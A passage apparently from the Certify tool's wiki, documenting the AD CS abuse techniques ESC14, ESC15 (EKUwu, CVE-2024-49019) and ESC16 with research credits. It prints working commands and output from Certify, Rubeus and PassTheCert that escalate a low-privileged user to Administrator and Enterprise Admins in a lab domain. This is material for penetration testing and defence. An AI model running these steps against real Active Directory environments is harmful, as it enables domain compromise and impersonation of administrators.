  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  fsIjncNqfhwgn2G5ixAolw==
  ASREP (key)              :  67CA9CAE3051A4E05EB9CA2B9ED9309C
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, we should now have a ticket in our Kerberos ticket list that contains `Enterprise Admins` membership. We can verify this by attempting to execute `whoami /all` on a domain controller.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock { whoami /all }

USER INFORMATION
----------------

User Name    SID
============ =============================================
corp\lowpriv S-1-5-21-976219687-1556195986-4104514715-1100


GROUP INFORMATION
-----------------

Group Name                Type   SID                                           Attributes
========================= ====== ============================================= ==================================================
...
CORP\TemporaryAdmins      Group  S-1-5-21-976219687-1556195986-4104514715-1102 Mandatory group, Enabled by default, Enabled group
CORP\Enterprise Admins    Group  S-1-5-21-976219687-1556195986-4104514715-519  Mandatory group, Enabled by default, Enabled group
...
```

# ESC14 - Explicit Certificate Mapping
ESC14 is a misconfiguration in Active Directory, which stems from insecure management of security attributes. Specifically, the `altSecurityIdentities` attribute (explicit certificate mapping) of a domain principal can be abused to compromise its account.

The configuration was first described by [Géraud de Drouas](https://github.com/gdedrouas) in [this git page](https://github.com/gdedrouas/Exchange-AD-Privesc/blob/master/Alt-Security-Identities/Alt-Security-Identities.md), later highlighted by [Jean Marsault](https://twitter.com/iansus) in [this blogpost](https://www.riskinsight-wavestone.com/en/2021/06/microsoft-adcs-abusing-pki-in-active-directory-environment/#section-3-4), and then tagged `ESC14` by [Jonas Bülow Knudsen](https://medium.com/@jonasblowknudsen) in [this blogpost](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9).

There are currently three documented methods for exploiting this vulnerability.
- Overwrite the `altSecurityIdentities` attribute to compromise an account.
  - Enroll in a certificate with an attacker-controlled principal.
  - Add an explicit certificate mapping from the certificate to the attribute.
  - Authenticate as the target account.
- Abuse an existing `X509RFC822` entry in the `altSecurityIdentities` attribute of a principal.
  - Modify the `mail` attribute of an attacker-controlled principal.
  - Enroll in a certificate with the attacker-controlled principal.
  - Authenticate as the target principal (only works against users).
- Abuse an existing `X509IssuerSubject` or `X509SubjectOnly` entry in the `altSecurityIdentities` attribute of a principal.
  - Modify the `cn` or `dNSHostName` attribute of an attacker-controlled principal.
  - Enroll in a certificate with the attacker-controlled principal.
  - Authenticate as the target principal.

While these are interesting attack techniques, there are little to no relevant functionality in Certify that supports the ESC14 abuse scenario (except for requesting certificates), so we refer to [this blogpost](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9) for further information about ESC14.

# ESC15 - EKUwu (Application Policy Injection)
ESC15 is a vulnerability disclosed by [Justin Bollinger](https://www.linkedin.com/in/jcbollinger) in [this blogpost](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc), which details an insecurity in the way Active Directory Certificate Services (AD CS) handles application policy extensions in certificate requests for certificate templates with schema version 1.

According to the MSRC security guidance for [CVE-2024-49019 (EKUwu)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2024-49019), the vulnerability has been **patched** in November 2024. 

In unpatched environments, if a certificate template has schema version 1 and allows the requester to supply arbitrary subject details, it is possible to include a custom application policy extension with the certificate request and have it embedded into the issued certificate. This allows an attacker to inject arbitrary application policies into certificate requests for templates whose Extended Key Usages (EKUs) does not contain a desired value, potentially allowing for the following attacks:
- Inject the `Client Authentication` (`1.3.6.1.5.5.7.3.2`) application policy and carry out an [ESC1](#esc1---misconfigured-client-authentication-templates) attack.
- Inject the `Certificate Request Agent` (`1.3.6.1.4.1.311.20.2.1`) application policy and carry out an [ESC3](#esc3---misconfigured-certificate-request-agent-templates) attack.

We can search for certificate templates with these conditions using the `enum-templates --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Enabled certificate templates found using the current filter parameters:

    CA Name                               : ca01.corp.local\CORP-CA01-CA
    Template Name                         : WebServer
+   Schema Version                        : 1
    Validity Period                       : 2 years
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : ENROLLEE_SUPPLIES_SUBJECT
    Enrollment Flag                       : NONE
    Manager Approval Required             : False
    Authorized Signatures Required        : 0
+   Extended Key Usage                    : Server Authentication
+   Certificate Application Policies      : <null>
    Vulnerabilities
      ESC15                               : The template has schema version 1 and allows enrollees to supply subject.
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : NT AUTHORITY\Authenticated Users   S-1-5-11
      Object Control Permissions

Certify completed in 00:00:00.6124414
```

Once we have identified a vulnerable ESC15 certificate template that our attacker-controlled user has enrollment rights for, we can request a certificate based on the template, and include a Subject Alternative Name (SAN) for a target user that we want to impersonate (e.g. `Administrator`) as well as the application policy we want to inject (e.g. `Client Authentication`).

This can be done using the `request` command from Certify. The SAN can be in either of the formats `UserPrincipalName` (`--upn`), `DnsName` (`--dns`), or `Rfc822Name` (`--email`). For environments where *Strong Certificate Mapping* is enabled, the security identifier (SID) of the target user must also be supplied with the `--sid` parameter.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template WebServer --upn Administrator --sid S-1-5-21-976219687-1556195986-4104514715-500 --application-policy 1.3.6.1.5.5.7.3.2

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : WebServer
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Subject Alt Name(s)     : Administrator
[*] Sid Extension           : S-1-5-21-976219687-1556195986-4104514715-500
[*] Application Policies    : 1.3.6.1.5.5.7.3.2

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.6579609
```

Unfortunately, we cannot use the issued certificate to authenticate over Kerberos PKINIT with [Rubeus](https://github.com/GhostPack/Rubeus), as the protocol evaluates only the `Extended Key Usage` extension of an authentication certificate. However, the LDAP Schannel protocol also evalutes the `Application Policy` extension of an authentication certificate, so we can authenticate to LDAPS using [PassTheCert](https://github.com/AlmondOffSec/PassTheCert/). 

First, we write the issued certificate to a file (`cert.pfx`).

```pwsh
[IO.File]::WriteAllBytes("cert.pfx", [Convert]::FromBase64String("MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh..."))
```

Then, we can authenticate over LDAP Schannel with `PassTheCert` and confirm that we have successfully elevated our privileges by impersonating the `Administrator` user.

```
> PassTheCert.exe --server dc01.corp.local --cert-path cert.pfx --whoami
Querying LDAP As : u:CORP\Administrator
```

# ESC16 - Security Extension Disabled on Certificate Authority
ESC16 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from insecure management of security features. Specifically, if the `szOID_NTDS_CA_SECURITY_EXT` (`1.3.6.1.4.1.311.25.2`) extension (the SID security extension) is on the list of disabled extensions for a certificate authority, the certificate authority will not include a SID security extension in any issued certificates.

The configuration was first described in 2022 by [Will Schroeder](https://x.com/harmj0y) in [this blogpost](https://posts.specterops.io/certificates-and-pwnage-and-patches-oh-my-8ae0f4304c1d) as a temporary workaround for the interaction between [ESC7](#esc7---vulnerable-certificate-authority-access-control) and [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2), but was later tagged `ESC16` by [Oliver Lyak](https://github.com/ly4k). This vulnerability is identical to that of [ESC9](#esc9---security-extension-disabled-on-certificate-template) but covers all certificates issued by the certificate authority rather than just certificates issued from a specific template.

We can search for certificate authorities with these vulnerabilities using the `enum-cas --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-cas --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    ...

[*] NTAuthCertificates - Certificates that enable authentication:

    ...

[*] Enterprise/enrollment certificate authorities:

    Enterprise CA Name            : CORP-CA01-CA
    DNS Hostname                  : ca01.corp.local
    FullName                      : ca01.corp.local\CORP-CA01-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=CORP-CA01-CA, DC=corp, DC=local
    Cert Thumbprint               : CFBDC6826AC074EF86BE7774F959A2FF5F322DDC
    Cert Serial                   : 12D3E574A63DE7854A9E5A1F4CD56490
    Cert Start Date               : 21/05/2025 12.13.47
    Cert End Date                 : 21/05/2030 12.23.46
    Cert Chain                    : CN=CORP-CA01-CA,DC=corp,DC=local
    User Specifies SAN            : Disabled
    RPC Request Encryption        : Enabled
    RPC Admin Encryption          : Enabled
+   Disabled Extensions           : <unknown> (1.3.6.1.4.1.311.25.2)
    Vulnerabilities
+     ESC16                       : The CA has disabled the security extension.
    CA Permissions
      Owner: BUILTIN\Administrators             S-1-5-32-544

      Access Rights                                     Principal
      Allow  Enroll                                     NT AUTHORITY\Authenticated Users   S-1-5-11
    Enrollment Agent Restrictions : None

    Enabled Certificate Templates:
        ...

Certify completed in 00:00:00.5293547
```

For further information about the abuse scenario for this vulnerability, please refer to [ESC9](#esc9---security-extension-disabled-on-certificate-template).